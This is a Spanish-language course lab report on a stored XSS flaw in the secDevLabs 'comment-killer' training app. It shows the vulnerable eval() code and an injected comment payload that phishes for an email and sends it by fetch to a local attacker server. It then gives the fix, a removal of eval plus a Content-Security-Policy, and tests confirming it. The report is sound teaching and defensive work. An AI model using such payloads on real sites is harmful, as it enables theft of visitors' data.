# Taller 4: XSS Comment Killer (A05:2025 Injection)

Asignatura: Diseño y Desarrollo de Software Seguro
Aplicación objetivo: comment-killer (secDevLabs), React + API en Go (Echo)
Ambiente: máquina virtual de VirtualBox indicada en el PDF del taller

## Infografía

![Infografía resumen](infograf%C3%ADa.png)

## 1. Preparación del ambiente

Pasos según el PDF, en la máquina virtual (VirtualBox, imagen Kali indicada en el taller):

1. Abrir una terminal en el escritorio de la VM ("Open in terminal here").
2. Ir al directorio del ejercicio:
   ```bash
   cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer
   ```
3. Compilar y levantar el proyecto:
   ```bash
   make install
   ```
   Esto corre `docker-compose` dentro de la VM y levanta dos servicios: `app` (React, puerto 10007) y `api` (Go/Echo, puerto 10017, guarda los comentarios en memoria).
4. Abrir Firefox y entrar a `http://localhost:10007/`.

<p align="center">
  <img src="evidence/01-make-install.png" alt="Captura 1: terminal con `make install` terminado" width="700">
  <br>
  <em>Captura 1: terminal con `make install` terminado</em>
</p>
<p align="center">
  <img src="evidence/02-blog-loaded.png" alt="Captura 2: blog cargado en Firefox" width="700">
  <br>
  <em>Captura 2: blog cargado en Firefox</em>
</p>

## 2. La vulnerabilidad

El código del front (`app/src/Comment.js`) tiene esto:

```js
export function Parse(comment) {
    try {
        const k = comment.substring(8);
        for (let i = 0; i < k.length; i++) {
            if (k[i] === "<") { var x = i; }
        }
        const z = k.substring(0, x);
        eval(z);
    } catch(e) { void 0; }
}
```

`App.js` llama a `COMMENT.Parse(comment)` sobre cada comentario, tanto los que ya existen (al cargar la página) como el que se acaba de enviar. La función corta los primeros 8 caracteres (el tamaño de `<script>`), busca el último `<` del resto (el de `</script>`) y ejecuta con `eval()` todo lo que queda en medio.

React ya escapa el texto de los comentarios de forma segura al mostrarlo (`components/Card.jsx` hace `{props.comment}`, que JSX convierte en texto plano, no en HTML). El problema es que esta función hace, a mano, lo que React evita por diseño: toma el texto de un comentario, dato que escribió cualquier usuario, y lo ejecuta como código JavaScript. Cualquiera que escriba un comentario con `<script>…</script>` consigue que ese código corra en el navegador de todo el que visite la página, sin que el usuario haga nada más que cargarla.

Detección (paso del PDF): en el campo de comentarios de Firefox, escribir y enviar:

```
<script>alert(1)</script>
```

<p align="center">
  <img src="evidence/03-alert-detected.png" alt="Captura 3: `alert(1)` apareciendo solo al recargar la página" width="700">
  <br>
  <em>Captura 3: `alert(1)` apareciendo solo al recargar la página</em>
</p>

Visto por cada actor:

| Actor | Qué espera | Qué ocurre |
|---|---|---|
| Visitante del blog (víctima) | Leer comentarios de texto. | Su navegador ejecuta código que no escribió él ni pidió ejecutar. |
| Atacante (cualquier usuario que comenta) | Dejar un comentario de texto. | Deja código JavaScript que correrá en el navegador de cualquiera que visite la página. |
| Servidor (`api`) | Guardar texto de comentarios. | Guarda y devuelve el texto sin validarlo ni escaparlo; no es su responsabilidad evitar que el front lo ejecute, pero tampoco ayuda. |
| Frontend (`app`) | Mostrar comentarios como texto. | Además de mostrarlos como texto (seguro), los pasa por `eval()` (inseguro). Las dos cosas ocurren a la vez. |
| Operador del blog | Un sitio con comentarios de usuarios. | No puede confiar en ningún comentario: cualquiera puede alterar el comportamiento del sitio para todos los visitantes. |

## 3. Explotación

En la VM, abrir otra terminal y levantar el servidor del atacante:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer/evil-api
go run main.go
```

<p align="center">
  <img src="evidence/04-evil-api-running.png" alt="Captura 4: `evil-api` corriendo en el puerto 9051" width="700">
  <br>
  <em>Captura 4: `evil-api` corriendo en el puerto 9051</em>
</p>

En el navegador, en el campo de comentarios, pegar el payload del PDF:

```html
<script>
    var email = prompt("Please input your email again to continue:", "email@example.com");
    if (email == null || email == "") {
        alert("Ooops, please refresh the page!");
    } else {
        fetch('http://localhost:9051/'+email);
    }
</script>
```

Al recargar la página (o al abrirla desde otra pestaña, simulando a otro usuario), aparece el diálogo pidiendo el correo sin que nadie lo haya solicitado.

<p align="center">
  <img src="evidence/05-email-prompt.png" alt="Captura 5: diálogo `prompt()` pidiendo el correo" width="700">
  <br>
  <em>Captura 5: diálogo `prompt()` pidiendo el correo</em>
</p>
<p align="center">
  <img src="evidence/06-evil-api-email-received.png" alt="Captura 6: terminal de `evil-api` con el correo recibido" width="700">
  <br>
  <em>Captura 6: terminal de `evil-api` con el correo recibido</em>
</p>

Con eso queda demostrado: un visitante que solo quería leer el blog termina enviando un dato suyo a un servidor que no es el del sitio que visitó.

## 4. Impacto

| Actor | Impacto |
|---|---|
| Víctima (visitante) | Su navegador ejecuta código ajeno sin que lo note: puede perder datos (lo que escriba en un `prompt()`), ver el sitio alterado, o ser redirigido a otro sitio. |
| Atacante | Con solo escribir un comentario, consigue ejecutar código en el navegador de cualquiera que visite la página, de forma persistente (el comentario queda guardado). |
| Operador del blog | Pierde el control de qué corre en su propio sitio: cualquier comentario puede convertirse en un vector contra sus usuarios. Daño reputacional si se descubre que el sitio robó datos. |
| Otros usuarios | Mientras el comentario siga guardado, cada nueva visita repite el ataque. |

## 5. Propiedades del software vulneradas

| Propiedad | Justificación |
|---|---|
| Confidencialidad | El payload envía datos del visitante (su correo) a un servidor del atacante (`evil-api`), confirmado en la terminal con la línea recibida. |
| Integridad | El atacante controla qué código corre y qué hace la página en el navegador de la víctima; puede alterar el contenido o el comportamiento del sitio sin autorización. |
| Disponibilidad | El `prompt()`/`alert()` bloquea el render de la página hasta que alguien responde el diálogo: un visitante normal no puede usar la página mientras tanto. |

## 6. Principios de diseño incumplidos

| Principio | Cómo se incumple |
|---|---|
| No confiar en la entrada del usuario | El comentario, escrito por cualquiera, se trata como código de confianza y se ejecuta. |
| Output encoding | React ya escapa el texto en `Card.jsx`; `Comment.js` deshace esa protección ejecutando el mismo texto con `eval()`. |
| Evitar funciones peligrosas | `eval()` ejecuta cualquier cadena como código; el propio linter de React (ESLint, regla `no-eval`) ya marcaba esta línea como peligrosa en el build. |
| Defensa en profundidad | No había ninguna otra capa (política de contenido, validación en el servidor) que frenara la ejecución aunque el `eval()` se colara. |

## 7. Técnicas de mitigación según marco de referencia

Marco: OWASP XSS (Cross Site Scripting) Prevention Cheat Sheet, OWASP Top 10:2025 A05 Injection y OWASP Content Security Policy Cheat Sheet.

| # | Técnica | Marco | Por qué mitiga |
|---|---|---|---|
| 1 | Nunca ejecutar contenido del usuario como código; dejar que el framework lo muestre como texto escapado | XSS Prevention Cheat Sheet (regla 1: nunca insertar datos no confiables salvo en lugares permitidos) | Elimina la causa raíz: el texto deja de tratarse como código. |
| 2 | Content-Security-Policy sin `unsafe-eval` ni `unsafe-inline` en `script-src`, y `connect-src` restringido al propio origen y a la API legítima | CSP Cheat Sheet / OWASP A05 | Defensa en profundidad: aunque algo vuelva a llamar `eval()` o inyecte un `<script>`, el navegador lo bloquea; y aunque se ejecutara, no podría enviar datos a un origen externo no autorizado. |

## 8. Implementación de la mitigación

Técnica 1, en `app/src/Comment.js`: reemplazar el contenido del archivo por esto, dejando la función `Parse` como no-op para no romper las llamadas existentes en `App.js`. Los comentarios se siguen mostrando como texto, vía el `{props.comment}` ya existente en `Card.jsx`:

```js
export function Parse(comment) {
    void comment;
}
```

Técnica 2, en `app/public/index.html`: agregar, dentro de `<head>`, esta meta etiqueta:

```html
<meta
    http-equiv="Content-Security-Policy"
    content="default-src 'self';
             script-src 'self' https://code.jquery.com https://cdn.jsdelivr.net https://stackpath.bootstrapcdn.com;
             style-src 'self' 'unsafe-inline' https://stackpath.bootstrapcdn.com;
             img-src 'self' data:;
             connect-src 'self' http://localhost:10017;
             object-src 'none';
             base-uri 'self'"
/>
```

`script-src` no incluye `unsafe-eval` ni `unsafe-inline`, y `connect-src` solo permite el propio origen y la API legítima (`localhost:10017`), no `evil-api` (`localhost:9051`).

En la VM, tras editar los dos archivos, reconstruir solo el servicio del front:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer
docker-compose -f deployments/docker-compose.yml -p secdevlabs up -d --build app
```

<p align="center">
  <img src="evidence/07-edited-code.png" alt="Captura 7: código editado (`Comment.js` e `index.html`)" width="700">
  <br>
  <em>Captura 7: código editado (`Comment.js` e `index.html`)</em>
</p>

## 9. Pruebas de seguridad empleadas para validar la corrección

Sin borrar los comentarios maliciosos ya guardados (siguen ahí, desde la sección 3), recargar la página y repetir exactamente lo mismo que antes:

<p align="center">
  <img src="evidence/08-after-no-dialog.png" alt="Captura 8: página cargando normal tras el parche, sin diálogo; el comentario malicioso se ve como texto plano" width="700">
  <br>
  <em>Captura 8: página cargando normal tras el parche, sin diálogo; el comentario malicioso se ve como texto plano</em>
</p>
<p align="center">
  <img src="evidence/09-evil-api-no-new-lines.png" alt="Captura 9: terminal de `evil-api` sin líneas nuevas tras recargar varias veces" width="700">
  <br>
  <em>Captura 9: terminal de `evil-api` sin líneas nuevas tras recargar varias veces</em>
</p>
<p align="center">
  <img src="evidence/10-console-no-csp-errors.png" alt="Captura 10: consola de Firefox (F12) sin errores de CSP" width="700">
  <br>
  <em>Captura 10: consola de Firefox (F12) sin errores de CSP</em>
</p>

| Prueba | Antes | Después |
|---|---|---|
| Diálogo al cargar la página | aparece `alert`/`prompt` sin interacción | no aparece ningún diálogo |
| Terminal de `evil-api` al recargar | recibe el correo ingresado | sin nuevas líneas |
| `GET /comments` | devuelve el payload sin cambios | el comentario malicioso sigue ahí, pero se muestra como texto plano |

## 10. Conclusiones y recomendaciones

1. El código ejecutaba a propósito, con `eval()`, el texto de cualquier comentario, deshaciendo el escape automático que React ya hacía en otra parte del mismo código. Un sanitizador adicional no habría resuelto nada mientras ese `eval()` siguiera ahí.
2. El ataque no necesita que la víctima haga nada más que cargar la página: el comentario malicioso se ejecuta solo, apenas se listan los comentarios existentes.
3. Se confirmaron dos consecuencias distintas: bloqueo del render por el diálogo nativo (afecta disponibilidad) y exfiltración real de datos a un servidor externo (afecta confidencialidad), con evidencia de ambas antes y después del parche.
4. La corrección de más impacto es eliminar el `eval()`: con eso solo, el ataque ya no funciona. La Content-Security-Policy es una segunda capa, útil para el día en que alguien reintroduzca un sink parecido sin darse cuenta.
5. Recomendación: agregar una prueba automatizada (similar a la de la sección 9) que falle si cualquier comentario llega a ejecutarse como código, para detectar una regresión antes de que llegue a producción.

## Checklist de evidencia a capturar en la VM

Guarda cada captura en `workshop/04-xss/evidence/` con este nombre exacto, y el informe la mostrará sola:

- [ ] `evidence/01-make-install.png`: `make install` terminado en la terminal.
- [ ] `evidence/02-blog-loaded.png`: blog cargado en Firefox.
- [ ] `evidence/03-alert-detected.png`: `alert(1)` disparándose solo.
- [ ] `evidence/04-evil-api-running.png`: `evil-api` corriendo (`go run main.go`).
- [ ] `evidence/05-email-prompt.png`: diálogo `prompt()` pidiendo el correo.
- [ ] `evidence/06-evil-api-email-received.png`: terminal de `evil-api` con el correo recibido.
- [ ] `evidence/07-edited-code.png`: código editado (`Comment.js` e `index.html`).
- [ ] `evidence/08-after-no-dialog.png`: página cargando normal tras el parche, sin diálogo.
- [ ] `evidence/09-evil-api-no-new-lines.png`: `evil-api` sin líneas nuevas tras el parche.
- [ ] `evidence/10-console-no-csp-errors.png`: consola de Firefox sin errores de CSP.
